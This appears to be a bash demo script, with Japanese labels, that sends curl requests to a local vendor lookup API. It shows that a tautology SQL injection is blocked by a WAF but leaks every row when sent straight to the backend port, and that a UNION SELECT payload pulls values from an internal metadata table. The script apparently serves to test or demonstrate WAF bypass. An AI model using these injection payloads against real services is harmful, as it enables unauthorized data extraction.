#!/usr/bin/env bash
set -euo pipefail

echo "=== [1] WAF経由(:18080)で正常な検索 ==="
curl -sS -w "\nHTTP_STATUS:%{http_code}\n" -G "http://127.0.0.1:18080/api/v1/vendor/lookup" \
  --data-urlencode "account_code=101-000001"
echo ""

echo "=== [2] WAF経由(:18080)でSQLインジェクション送信 -> 403で遮断される ==="
curl -sS -w "\nHTTP_STATUS:%{http_code}\n" -G "http://127.0.0.1:18080/api/v1/vendor/lookup" \
  --data-urlencode "account_code=101-000001' OR '1'='1' -- "
echo ""

echo "=== [3] WAF非経由(:18081)へ直接SQLインジェクション送信 -> 全10件流出 ==="
curl -sS -w "\nHTTP_STATUS:%{http_code}\n" -G "http://127.0.0.1:18081/api/v1/vendor/lookup" \
  --data-urlencode "account_code=101-000001' OR '1'='1' -- "
echo ""

echo "=== [4] WAF非経由(:18081)へUNION SELECT送信 -> 別テーブル(stg_internal_meta)の値を取得 ==="
curl -sS -w "\nHTTP_STATUS:%{http_code}\n" -G "http://127.0.0.1:18081/api/v1/vendor/lookup" \
  --data-urlencode "account_code=' UNION SELECT 'META', meta_key, meta_value, '-', '-' FROM stg_internal_meta -- "
echo ""
